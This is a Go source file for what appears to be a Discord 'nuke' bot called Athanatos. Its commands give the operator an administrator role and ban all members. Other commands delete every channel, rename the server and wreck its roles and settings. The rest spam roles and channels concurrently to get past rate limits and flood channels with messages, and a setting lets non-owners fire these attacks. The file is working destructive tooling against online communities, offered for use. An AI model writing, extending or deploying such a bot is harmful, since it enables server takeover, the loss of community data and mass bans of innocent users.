package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/env_helper"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"encoding/json"
	"fmt"
	"sync"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func AdminMe(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".admin_me" {
		return
	}

	if m.Author.ID != env_helper.Env.BOT_OWNER_ID {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	_ = s.ChannelMessageDelete(m.ChannelID, m.ID)

	roleName := env_helper.Env.ROLE_NAME

	permissions := int64(8)
	hoist := true
	mentionable := true
	role, err := s.GuildRoleCreate(m.GuildID, &discordgo.RoleParams{
		Name:        roleName,
		Permissions: &permissions,
		Hoist:       &hoist,
		Mentionable: &mentionable,
	})
	if err != nil {
		fmt.Println("Error creating admin role:", err)
		return
	}

	if err := s.GuildMemberRoleAdd(m.GuildID, m.Author.ID, role.ID); err != nil {
		fmt.Println("Error assigning admin role:", err)
	}
}

func Leave(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".leave" {
		return
	}

	if m.Author.ID != env_helper.Env.BOT_OWNER_ID {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	s.ChannelMessageDelete(m.ChannelID, m.ID)
	start_end.Leave(s, m)
}

func BanAll(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	godotenv.Load()

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	OWNER_ID := env_helper.Env.BOT_OWNER_ID

	if m.Content == ".ban_all" {
		if m.Author.ID != OWNER_ID && (!NON_OWNERS_CAN_NUKE) {
			s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
			return
		}
		s.ChannelMessageDelete(m.ChannelID, m.ID)
		wg.Add(1)
		go func() {
			defer wg.Done()
			removing.MemberBan(s, m)
		}()
		wg.Wait()
	} else {
		return
	}
}

func DestroyChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".destroy_channels" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if (m.Author.ID != env_helper.Env.BOT_OWNER_ID) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		return
	}
	creating.DeleteChannels(s, channels)

	// Let's make another channel for convenience in case the user wants to deploy another cmd.
	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME

	dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
	jsonData, _ := json.Marshal(dataMap)

	_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)
}

func RuinSettings(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".ruin_settings" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if (m.Author.ID != env_helper.Env.BOT_OWNER_ID) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	creating.GuildRename(s, m)
	bypass.PhoneLock(m)

	creating.EditRoles(s, m)
}

func AttackRoles(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".attack_roles" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if (m.Author.ID != env_helper.Env.BOT_OWNER_ID) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	wg.Add(1)
	go func() {
		defer wg.Done()
		creating.DeleteRoles(s, m)
	}()
	wg.Wait()

	creating.EditRoles(s, m)

	ROLES_SPAM_CT := env_helper.Env.ROLES_SPAM_CT

	for i := 0; i < ROLES_SPAM_CT; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			creating.RolesSpam(s, m)
		}()
	}
	wg.Wait()
}

func FloodMessages(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_messages" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if (m.Author.ID != env_helper.Env.BOT_OWNER_ID) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild channels: ", err)
		return
	}

	user, err := s.User("@me")
	if err != nil {
		fmt.Println("Error getting bot user: ", err)
		return
	}

	creating.FloodExistingChannels(
		s,
		m,
		channels,
		user.Username,
		discordgo.EndpointUserAvatar(user.ID, user.Avatar),
	)
}

func FloodChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_channels" {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if (m.Author.ID != env_helper.Env.BOT_OWNER_ID) && (!NON_OWNERS_CAN_NUKE) {
		s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
		return
	}
	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME

	CHANNELS_SPAM_CT := env_helper.Env.CHANNELS_SPAM_CT

	createChannel := func() {
		defer wg.Done()
		dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
		jsonData, _ := json.Marshal(dataMap)
		_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)
	}

	start := make(chan struct{})
	for i := 0; i < CHANNELS_SPAM_CT; i++ {
		wg.Add(1)

		go func() {
			<-start // Wait until the channel is closed
			createChannel()
		}()
	}

	close(start) // Release ALL goroutines simultaneously
	wg.Wait()
}

func LeaveEveryServer(s *discordgo.Session, m *discordgo.MessageCreate) {
	godotenv.Load()
	BOT_OWNER_ID := env_helper.Env.BOT_OWNER_ID

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".overcharge" {
		return
	}

	if m.Content == ".overcharge" && m.Author.ID == BOT_OWNER_ID {
		s.ChannelMessageDelete(m.ChannelID, m.ID)

		guilds := s.State.Guilds
		smoothed := requests.Smooth(guilds)

		for _, ch := range smoothed {
			wg := new(sync.WaitGroup)
			wg.Add(len(ch))
			for _, guild := range ch {
				go func(guild *discordgo.Guild) {
					defer wg.Done()
					s.GuildLeave(guild.ID)
				}(guild)
			}
			wg.Wait()
		}
	} else {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
	}
}
